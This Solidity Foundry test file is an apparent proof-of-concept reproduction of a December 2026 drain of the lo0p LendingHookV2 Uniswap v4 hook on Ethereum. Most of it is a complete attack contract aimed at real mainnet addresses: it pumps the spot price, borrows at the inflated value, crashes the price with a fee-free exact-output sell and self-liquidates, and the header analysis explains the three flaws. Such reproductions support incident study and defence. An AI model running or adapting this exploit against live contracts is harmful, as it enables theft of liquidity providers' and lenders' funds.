// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import {Test} from "forge-std/Test.sol";
import {Vm} from "forge-std/Vm.sol";

// lo0p (LendingHookV2) Uniswap-v4-hook price-manipulation drain PoC (Ethereum, 2026-12-15). Offline suite.
//
// Reproduces the realized loss end to end on a localhost anvil fork warmed from the archive. Every
// protocol call is a typed call on the real verified contracts in the snapshot: the Uniswap v4
// PoolManager, the lo0p LendingHookV2, the LOOP token and the Aave v3 WrappedTokenGateway/Pool. The
// exploit path uses NO deal/vm.store/vm.mock of any protocol identity; the only cheats are vm.roll /
// vm.warp (the attack genuinely spanned blocks on-chain) and vm.recordLogs. The negative control deals
// its own capital because the benign path has no loan proceeds to fund the buy.
//
// @KeyInfo - Total Lost : ~96.26 ETH gross drained from the lo0p LOOP/ETH pool (attacker nets ~19.19 ETH on-chain)
// Attacker EOA    : 0x66A454B5060d9C4ab192347340707a6d5202e7c9
// Funder EOA      : 0x03a71884Af49450F44598cC380e99e27dF310f8f (Aave v3 credit-delegation borrower)
// Attack Contract : 0x6f6B2B1E5a7CC2c3BB81C1002025402e0aca7a40 -> 0x5c371720648df0e83a9d573a602dfdfd9859070a
// Vulnerable      : 0xB0cc755B03aBf0b981Dd57A0FB12b8a54E08facc (lo0p LendingHookV2) via
//                   0x000000000004444c5dC75cB358380D2e3dE08A90 (Uniswap v4 PoolManager)
// LOOP token      : 0x00000000000050806673B532D7486ac114c1De3F
// Deploy+Buy Tx   : https://etherscan.io/tx/0xc2b82538d956e2b251c6678101a20bfd8d7cfb3fadfcd50632d4ff7103cfb305 (block 26637449)
// Finale Tx       : https://etherscan.io/tx/0x68712a8af99bbefe16c6be049830d664b6a2ff2459b8b5c3073df3e1f57dd2db (block 26637452)
// Chain           : Ethereum, fork at block 26637448 (parent of the price-pump buy)
//
// @Analysis
// Three defects compose into a self-funded price-manipulation drain of the LendingHookV2 lending AMM:
//
//  1. borrow() prices collateral at the INSTANT spot price (getSlot0) and lends LTV_BPS = 40% of that
//     value. The only manipulation guard is a same-block lockout: `if (block.number <= lastSwapBlock)
//     revert`. Waiting a single block after moving the price clears lastSwapBlock, so the inflated spot
//     is trusted.
//  2. afterSwap() charges the 1% SELL fee only on exact-INPUT sells (`if (params.amountSpecified >= 0)
//     return`). An exact-OUTPUT sell pays no fee, so the price can be crashed for free.
//  3. liquidate() only rate-limits against lastLiquidationBlock, not lastSwapBlock, so a position can
//     be crashed with a swap and self-liquidated in the SAME transaction. The hook dumps the collateral
//     into the pool the attacker just drained, recovering only a few ETH against a full-value debt.
//
// Ownership is renounced (owner == address(0)) and every entrypoint used here is public and
// permissionless.

address constant PM = 0x000000000004444c5dc75cB358380D2e3dE08A90;
address constant LOOP_TOKEN = 0x00000000000050806673B532D7486ac114c1De3F;
address constant HOOK = 0xB0cc755B03aBf0b981Dd57A0FB12b8a54E08facc;
address constant FEE_COLLECTOR = 0x6beAc0dd77044A9B6D290efC8Fb95D1fd670a415;
address constant ATTACKER = 0x66A454B5060d9C4ab192347340707a6d5202e7c9;
address constant FUNDER = 0x03a71884aF49450F44598cC380E99e27df310f8F;
address constant AAVE_GATEWAY = 0xd01607c3C5eCABa394D8be377a08590149325722; // WrappedTokenGatewayV3
address constant AAVE_POOL = 0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2; // Aave v3 Pool
address constant VDEBT_WETH = 0xeA51d7853EEFb32b6ee06b1C12E6dcCA88Be0fFE; // variableDebtEthWETH

int24 constant TICK_SPACING = 60;

// Uniswap v4 rejects price limits equal to TickMath's bounds, so use the usable bounds (+/- 1).
uint160 constant MIN_SQRT_PRICE_PLUS_1 = 4_295_128_740;
uint160 constant MAX_USABLE_SQRT_PRICE = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341;

interface IERC20 {
    function balanceOf(
        address
    ) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

struct PoolKey {
    address currency0;
    address currency1;
    uint24 fee;
    int24 tickSpacing;
    address hooks;
}

struct SwapParams {
    bool zeroForOne;
    int256 amountSpecified;
    uint160 sqrtPriceLimitX96;
}

interface IUniswapV4PoolManager {
    function unlock(
        bytes calldata data
    ) external returns (bytes memory);
    function swap(
        PoolKey memory key,
        SwapParams memory params,
        bytes calldata hookData
    ) external returns (int256);
    function settle() external payable returns (uint256);
    function sync(
        address currency
    ) external;
    function take(address currency, address to, uint256 amount) external;
}

interface ILendingHook {
    function borrow(
        uint256 collateralLOOP
    ) external returns (uint256 boundBand, uint256 debtETH);
    function liquidate(address user, uint256 boundBand) external;
    function isUnderwater(address user, uint256 boundBand) external view returns (bool);
    function owner() external view returns (address);
    function started() external view returns (bool);
}

interface IWETHGateway {
    function repayETH(address pool, uint256 amount, address onBehalfOf) external payable;
}

contract Lo0p_exp is Test {
    IUniswapV4PoolManager constant MANAGER = IUniswapV4PoolManager(PM);

    uint256 internal constant FORK_BLOCK = 26_637_448;
    uint256 internal startCapital; // the real Aave-borrowed capital already in the EOA at the fork block

    Lo0pExploit internal exploit;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", FORK_BLOCK);

        vm.label(ATTACKER, "Attacker EOA");
        vm.label(FUNDER, "Funder EOA (Aave borrower)");
        vm.label(HOOK, "lo0p LendingHookV2");
        vm.label(PM, "Uniswap v4 PoolManager");
        vm.label(LOOP_TOKEN, "LOOP");
        vm.label(FEE_COLLECTOR, "lo0p FeeCollector");
        vm.label(AAVE_GATEWAY, "Aave WrappedTokenGatewayV3");

        // Deploy the attack contract and hand it the attacker's REAL pre-exploit ETH (no deal()).
        // The ~73 ETH is the Aave credit-delegation borrow that already settled on-chain three blocks
        // earlier; the fork inherits it in the EOA's balance.
        startCapital = ATTACKER.balance;
        exploit = new Lo0pExploit();
        vm.prank(ATTACKER);
        (bool ok,) = address(exploit).call{value: startCapital}("");
        require(ok, "fund exploit");
    }

    function testExploit() public {
        // Gate / sanity: the capital and the debt are real fork state, nothing is dealt or minted.
        assertApproxEqAbs(startCapital, 73 ether, 0.01 ether, "capital should be the ~73 ETH Aave borrow");
        assertEq(IERC20(LOOP_TOKEN).balanceOf(address(exploit)), 0, "attack contract pre-held LOOP");
        assertEq(ILendingHook(HOOK).owner(), address(0), "hook ownership must be renounced (permissionless)");
        assertTrue(ILendingHook(HOOK).started(), "public swaps must already be open");
        uint256 aaveDebtStart = IERC20(VDEBT_WETH).balanceOf(FUNDER);
        assertApproxEqAbs(aaveDebtStart, 73 ether, 0.05 ether, "live Aave WETH debt should be ~73 ETH");

        uint256 pmEthBefore = PM.balance;

        // 1. Pump: exact-output buy of 672,000 LOOP. Sets lastSwapBlock to this block.
        exploit.buy();

        // 2. Advance past the buy block to clear borrow()'s same-block lockout. The real attack spanned
        //    blocks 26637449 (buy) -> 26637452 (finale); we reproduce that gap with vm.roll.
        vm.roll(FORK_BLOCK + 4);
        vm.warp(block.timestamp + 48);

        // 3. borrow against the inflated spot, 4. fee-free exact-output sell + dump, 5. same-tx self-liquidation.
        vm.recordLogs();
        exploit.finish();
        uint256 liqProceeds = _readLiquidationProceeds();

        uint256 grossDrained =
            exploit.ethFromBorrow() + exploit.ethFromSellExactOut() + exploit.ethFromDump() + liqProceeds;

        // 6. Repay the Aave loan in full, proving the 73 ETH was real debt and not free capital.
        exploit.repayAave();
        uint256 aaveDebtEnd = IERC20(VDEBT_WETH).balanceOf(FUNDER);

        // Forward the net proceeds to the attacker EOA.
        exploit.sweep(ATTACKER);

        // Results
        emit log_named_decimal_uint("borrow debt lent out", exploit.ethFromBorrow(), 18);
        emit log_named_decimal_uint("fee-free exact-out sell", exploit.ethFromSellExactOut(), 18);
        emit log_named_decimal_uint("liquidation proceeds recovered", liqProceeds, 18);
        emit log_named_decimal_uint("gross ETH drained from pool", grossDrained, 18);
        emit log_named_decimal_uint("pool-manager ETH delta", pmEthBefore - PM.balance, 18);
        emit log_named_decimal_uint("attacker net profit", ATTACKER.balance, 18);

        // Core of the bug, independent of the exact magnitude:
        //  - the exact-output sell pulled a full 33 ETH out of the pool with ZERO fee taken;
        //  - the self-liquidation recovered only a tiny fraction of the ETH the hook had lent.
        assertEq(exploit.ethFromSellExactOut(), 33 ether, "exact-output sell should be fee-free full size");
        assertLt(liqProceeds, exploit.ethFromBorrow() / 5, "liquidation should recover far less than it lent");

        // Loan is fully repaid: the 73 ETH was real Aave debt, not free capital.
        assertLt(aaveDebtEnd, 0.01 ether, "Aave loan not repaid");

        // Sign check that would fail under any of the three fixes (TWAP collateral pricing, fee on
        // exact-output sells, or a lastSwapBlock guard in liquidate): the attack must end in the black.
        assertGt(ATTACKER.balance, 15 ether, "attack must be net profitable after repaying the loan");
    }

    // Negative control: the SAME entry (pump with the fee-free exact-output buy, wait a block) but
    // WITHOUT the lending drain — no borrow(), no self-liquidation. The pumped LOOP is simply sold
    // back. A pump-and-dump round trip only pays the 1% sell fee and the AMM curvature, so it cannot
    // profit. This isolates borrow()+liquidate() (the lending drain) as the sole source of the gain.
    // Cheat-OK: the capital is dealt because the benign path has no Aave loan proceeds to fund the buy.
    function testControl_RoundTripNoProfit() public {
        Lo0pExploit ctrl = new Lo0pExploit();
        vm.deal(address(ctrl), startCapital);
        uint256 beforeBal = address(ctrl).balance;

        ctrl.buy();
        vm.roll(FORK_BLOCK + 4);
        vm.warp(block.timestamp + 48);
        ctrl.sellAll(); // sell every LOOP back, no borrow, no liquidate

        int256 net = int256(address(ctrl).balance) - int256(beforeBal);
        emit log_named_decimal_int("control net ETH (buy+sell, no borrow/liquidate)", net, 18);
        assertLt(net, 0, "benign pump-and-dump round trip must not profit");
    }

    // Pull the ethProceeds field out of the hook's Liquidated event recorded during finish().
    // event Liquidated(address indexed victim, address indexed liquidator, uint256 indexed boundBand,
    //                  uint256 collateralLOOP, uint256 ethProceeds, uint256 bountyETH, uint256 toReplenish)
    function _readLiquidationProceeds() internal returns (uint256 ethProceeds) {
        bytes32 topic0 = 0x0661566a836c2d45c02e28816c5d4958d7684b29ab0cfcb1025ff7eed3000e7a;
        Vm.Log[] memory logs = vm.getRecordedLogs();
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].emitter == HOOK && logs[i].topics[0] == topic0) {
                (, ethProceeds,,) = abi.decode(logs[i].data, (uint256, uint256, uint256, uint256));
                return ethProceeds;
            }
        }
        revert("no Liquidated event");
    }
}

contract Lo0pExploit {
    IUniswapV4PoolManager private constant MANAGER = IUniswapV4PoolManager(PM);

    PoolKey private poolKey = PoolKey({
        currency0: address(0), // native ETH
        currency1: LOOP_TOKEN,
        fee: 0,
        tickSpacing: TICK_SPACING,
        hooks: HOOK
    });

    enum Action {
        BUY,
        SELL_EXACT_OUT,
        DUMP
    }

    // On-chain amounts, reproduced to the wei.
    uint256 private constant BUY_LOOP_OUT = 672_000 ether; // exact-output buy
    uint256 private constant COLLATERAL = 485_000 ether; // posted to borrow()
    uint256 private constant SELL_ETH_OUT = 33 ether; // fee-free exact-output sell

    // Recorded drain legs for the test's assertions.
    uint256 public ethFromBorrow;
    uint256 public ethFromSellExactOut;
    uint256 public ethFromDump;

    uint256 public band; // bound band returned by borrow()

    // Step 1: pump the spot price with an exact-output buy (no 1% fee on exact-output).
    function buy() external {
        MANAGER.unlock(abi.encode(Action.BUY, bytes("")));
    }

    // Steps 3-5: borrow at the inflated spot, crash the price fee-free, self-liquidate in one tx.
    function finish() external {
        // borrow() pulls the collateral via transferFrom and lends 40% of its spot value.
        IERC20(LOOP_TOKEN).approve(HOOK, COLLATERAL);
        (uint256 boundBand, uint256 debt) = ILendingHook(HOOK).borrow(COLLATERAL);
        band = boundBand;
        ethFromBorrow = debt;

        // Exact-output sell: pull 33 ETH out of the pool. afterSwap skips the 1% fee because
        // amountSpecified > 0, so this leg is free. This crashes the LOOP spot price.
        MANAGER.unlock(abi.encode(Action.SELL_EXACT_OUT, bytes("")));

        // Dump whatever LOOP is left (small exact-input tail; this one does pay the 1% fee).
        uint256 tail = IERC20(LOOP_TOKEN).balanceOf(address(this));
        if (tail > 0) {
            MANAGER.unlock(abi.encode(Action.DUMP, abi.encode(tail)));
        }

        // The position is now underwater at the crashed spot. liquidate() only guards
        // lastLiquidationBlock, so it runs in the same tx as the crash swaps above. The hook sells the
        // 485,000 LOOP collateral into the drained pool and routes nearly all of it to the FeeCollector;
        // we (the liquidator) only receive the small bounty.
        require(ILendingHook(HOOK).isUnderwater(address(this), band), "not underwater");
        ILendingHook(HOOK).liquidate(address(this), band);
    }

    // Benign control helper: sell the full LOOP balance back exact-input (pays the 1% fee).
    function sellAll() external {
        uint256 bal = IERC20(LOOP_TOKEN).balanceOf(address(this));
        if (bal > 0) {
            MANAGER.unlock(abi.encode(Action.DUMP, abi.encode(bal)));
        }
    }

    // Step 6: repay the Aave loan in full through the real gateway (onBehalfOf the funder).
    function repayAave() external {
        uint256 debt = IERC20(VDEBT_WETH).balanceOf(FUNDER);
        IWETHGateway(AAVE_GATEWAY).repayETH{value: debt + 0.01 ether}(AAVE_POOL, type(uint256).max, FUNDER);
    }

    function sweep(
        address to
    ) external {
        (bool ok,) = to.call{value: address(this).balance}("");
        require(ok, "sweep");
    }

    // Uniswap v4 unlock callback: the attacker acts as its own router.
    function unlockCallback(
        bytes calldata data
    ) external returns (bytes memory) {
        require(msg.sender == PM, "only PM");
        (Action action, bytes memory payload) = abi.decode(data, (Action, bytes));

        if (action == Action.BUY) {
            // zeroForOne (ETH -> LOOP), exact-output 672,000 LOOP.
            int256 packed = MANAGER.swap(
                poolKey,
                SwapParams({
                    zeroForOne: true,
                    amountSpecified: int256(BUY_LOOP_OUT),
                    sqrtPriceLimitX96: MIN_SQRT_PRICE_PLUS_1
                }),
                ""
            );
            uint256 ethOwed = uint256(uint128(-int128(packed >> 128))); // amount0 negative = we owe ETH
            MANAGER.sync(address(0));
            MANAGER.settle{value: ethOwed}();
            MANAGER.take(LOOP_TOKEN, address(this), BUY_LOOP_OUT);
            return "";
        }

        if (action == Action.SELL_EXACT_OUT) {
            // !zeroForOne (LOOP -> ETH), exact-output 33 ETH. amount1 negative = LOOP we owe.
            int256 packed = MANAGER.swap(
                poolKey,
                SwapParams({
                    zeroForOne: false,
                    amountSpecified: int256(SELL_ETH_OUT),
                    sqrtPriceLimitX96: MAX_USABLE_SQRT_PRICE
                }),
                ""
            );
            uint256 loopOwed = uint256(uint128(-int128(packed)));
            MANAGER.sync(LOOP_TOKEN);
            IERC20(LOOP_TOKEN).transfer(PM, loopOwed);
            MANAGER.settle();
            MANAGER.take(address(0), address(this), SELL_ETH_OUT);
            ethFromSellExactOut = SELL_ETH_OUT;
            return "";
        }

        // DUMP: !zeroForOne, exact-input of the remaining LOOP.
        uint256 loopIn = abi.decode(payload, (uint256));
        int256 p = MANAGER.swap(
            poolKey,
            SwapParams({
                zeroForOne: false,
                amountSpecified: -int256(loopIn),
                sqrtPriceLimitX96: MAX_USABLE_SQRT_PRICE
            }),
            ""
        );
        uint256 ethOut = uint256(uint128(int128(p >> 128))); // amount0 positive = ETH owed to us
        MANAGER.sync(LOOP_TOKEN);
        IERC20(LOOP_TOKEN).transfer(PM, loopIn);
        MANAGER.settle();
        MANAGER.take(address(0), address(this), ethOut);
        ethFromDump += ethOut;
        return "";
    }

    receive() external payable {}
}
